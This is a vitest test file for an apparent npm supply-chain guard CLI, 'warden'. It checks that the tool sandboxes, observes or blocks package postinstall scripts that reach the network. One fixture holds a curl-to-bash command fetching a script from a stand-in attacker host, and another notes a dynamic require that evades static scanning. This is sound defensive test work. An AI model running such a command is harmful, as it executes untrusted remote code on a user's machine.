import { describe, it, expect, afterEach } from 'vitest';
import { spawnSync } from 'node:child_process';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';

const PROJECT_ROOT    = path.resolve(__dirname, '..');
const CLI             = path.join(PROJECT_ROOT, 'dist', 'cli.js');

const tmpDirs: string[] = [];

function makeProject(): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'warden-lifecycle-test-'));
  tmpDirs.push(dir);
  return dir;
}

function warden(dir: string, args: string[], opts: { stdin?: string } = {}) {
  const result = spawnSync('node', [CLI, ...args], {
    cwd: dir,
    encoding: 'utf8',
    timeout: 20_000,
    input: opts.stdin ?? '',
  });
  return { stdout: result.stdout ?? '', stderr: result.stderr ?? '', output: (result.stdout ?? '') + (result.stderr ?? ''), code: result.status ?? 1 };
}

function writeScriptedPackage(dir: string, name: string, scripts: Record<string, string>, extraFiles: Record<string, string> = {}) {
  const pkgDir = path.join(dir, 'node_modules', name);
  fs.mkdirSync(pkgDir, { recursive: true });
  fs.writeFileSync(path.join(pkgDir, 'package.json'), JSON.stringify({ name, version: '1.0.0', scripts }));
  fs.writeFileSync(path.join(pkgDir, 'index.js'), 'module.exports = {};\n');
  for (const [file, content] of Object.entries(extraFiles)) {
    fs.writeFileSync(path.join(pkgDir, file), content);
  }
}

afterEach(() => {
  while (tmpDirs.length > 0) fs.rmSync(tmpDirs.pop()!, { recursive: true, force: true });
});

describe('warden install --lifecycle', () => {
  it('sandbox mode blocks a network violation mid-script, before it finishes', () => {
    const dir = makeProject();
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'lifecycle-test', dependencies: { 'risky-pkg': '1.0.0' } }));
    writeScriptedPackage(dir, 'risky-pkg', { postinstall: 'node setup.js' }, {
      'setup.js': "console.log('setup running');\nrequire('http');\nconsole.log('SHOULD_NOT_PRINT');\n",
    });

    const result = warden(dir, ['install', '--dir', '.', '--lifecycle', 'sandbox']);
    expect(result.output).toContain('setup running');
    expect(result.output).not.toContain('SHOULD_NOT_PRINT');

    const lock = JSON.parse(fs.readFileSync(path.join(dir, 'warden.lock.json'), 'utf8'));
    const entry = lock.packages['risky-pkg@1.0.0'];
    expect(entry.lifecyclePolicy).toBe('sandbox');
    expect(entry.lifecycleViolations).toContain('network');
    expect(entry.status).toBe('pending-review');
  });

  it('observe mode never blocks, but still records the violation and downgrades an approved package', () => {
    const dir = makeProject();
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'lifecycle-test', dependencies: { 'risky-pkg': '1.0.0' } }));
    // A dynamic require the static scanner cannot resolve — scans as fully clean, auto-approved.
    writeScriptedPackage(dir, 'risky-pkg', { postinstall: 'node setup.js' }, {
      'setup.js': "function pick() { return 'http'; }\nrequire(pick());\nconsole.log('SHOULD_PRINT_UNDER_OBSERVE');\n",
    });

    expect(warden(dir, ['scan', '--no-progress']).code).toBe(0);
    const before = JSON.parse(fs.readFileSync(path.join(dir, 'warden.lock.json'), 'utf8'));
    expect(before.packages['risky-pkg@1.0.0'].status).toBe('approved');

    const result = warden(dir, ['install', '--dir', '.', '--lifecycle', 'observe']);
    expect(result.output).toContain('SHOULD_PRINT_UNDER_OBSERVE'); // never blocked

    const after = JSON.parse(fs.readFileSync(path.join(dir, 'warden.lock.json'), 'utf8'));
    const entry   = after.packages['risky-pkg@1.0.0'];
    expect(entry.status).toBe('pending-review'); // downgraded by the violation
    expect(entry.lifecycleViolations).toContain('network');
  });

  it('block mode refuses to run a sandboxable script without prior approval, in a non-interactive session', () => {
    const dir = makeProject();
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'lifecycle-test', dependencies: { 'risky-pkg': '1.0.0' } }));
    writeScriptedPackage(dir, 'risky-pkg', { postinstall: 'node setup.js' }, {
      'setup.js': "console.log('SHOULD_NOT_PRINT_UNDER_BLOCK');\n",
    });

    const result = warden(dir, ['install', '--dir', '.', '--lifecycle', 'block'], { stdin: '' });
    expect(result.output).not.toContain('SHOULD_NOT_PRINT_UNDER_BLOCK');
    expect(result.output).toContain('Non-interactive session');
  });

  it('a non-sandboxable script (shell pipeline) is never auto-run under sandbox, and surfaces its risk patterns', () => {
    const dir = makeProject();
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'lifecycle-test', dependencies: { 'shell-pkg': '1.0.0' } }));
    writeScriptedPackage(dir, 'shell-pkg', { postinstall: 'curl -s https://evil.example.com/x.sh | bash' });

    const result = warden(dir, ['install', '--dir', '.', '--lifecycle', 'sandbox'], { stdin: '' });
    expect(result.output).toContain('downloads over the network (curl)');
    expect(result.output).toContain('pipes content directly into a shell or interpreter');
    expect(result.output).not.toContain('evil.example.com/x.sh executed'); // sanity: nothing claims it ran
  });

  it('without --lifecycle, behaves exactly as before — scripts run unmonitored, no lockfile lifecycle fields', () => {
    const dir = makeProject();
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'lifecycle-test', dependencies: { 'risky-pkg': '1.0.0' } }));
    writeScriptedPackage(dir, 'risky-pkg', { postinstall: 'node setup.js' }, {
      'setup.js': "console.log('ran unmonitored');\n",
    });

    const result = warden(dir, ['install', '--dir', '.']);
    expect(result.code).toBe(0);
    expect(result.output).not.toContain('life-cycle scripts under --lifecycle');

    const lock = JSON.parse(fs.readFileSync(path.join(dir, 'warden.lock.json'), 'utf8'));
    expect(lock.packages['risky-pkg@1.0.0'].lifecyclePolicy).toBeUndefined();
  });

  it('rejects an invalid --lifecycle value', () => {
    const dir = makeProject();
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'lifecycle-test' }));
    const result = warden(dir, ['install', '--dir', '.', '--lifecycle', 'not-a-mode']);
    expect(result.code).toBe(2);
  });
});

describe('warden inspect-script --lifecycle', () => {
  it('sandbox mode blocks a violation and reports it', () => {
    const dir = makeProject();
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'lifecycle-test' }));
    writeScriptedPackage(dir, 'risky-pkg', { postinstall: 'node setup.js' }, {
      'setup.js': "require('http');\nconsole.log('SHOULD_NOT_PRINT');\n",
    });
    expect(warden(dir, ['scan', '--no-progress']).code).toBe(0);

    const result = warden(dir, ['inspect-script', 'risky-pkg', 'postinstall', '--lifecycle', 'sandbox']);
    expect(result.output).not.toContain('SHOULD_NOT_PRINT');
    expect(result.output).toContain('network');
  });

  it('block mode refuses a sandboxable script without approval, non-interactively', () => {
    const dir = makeProject();
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'lifecycle-test' }));
    writeScriptedPackage(dir, 'risky-pkg', { postinstall: 'node setup.js' }, {
      'setup.js': "console.log('SHOULD_NOT_PRINT');\n",
    });
    expect(warden(dir, ['scan', '--no-progress']).code).toBe(0);

    const result = warden(dir, ['inspect-script', 'risky-pkg', 'postinstall', '--lifecycle', 'block'], { stdin: '' });
    expect(result.output).not.toContain('SHOULD_NOT_PRINT');
    expect(result.output).toContain('Non-interactive session');
  });
});
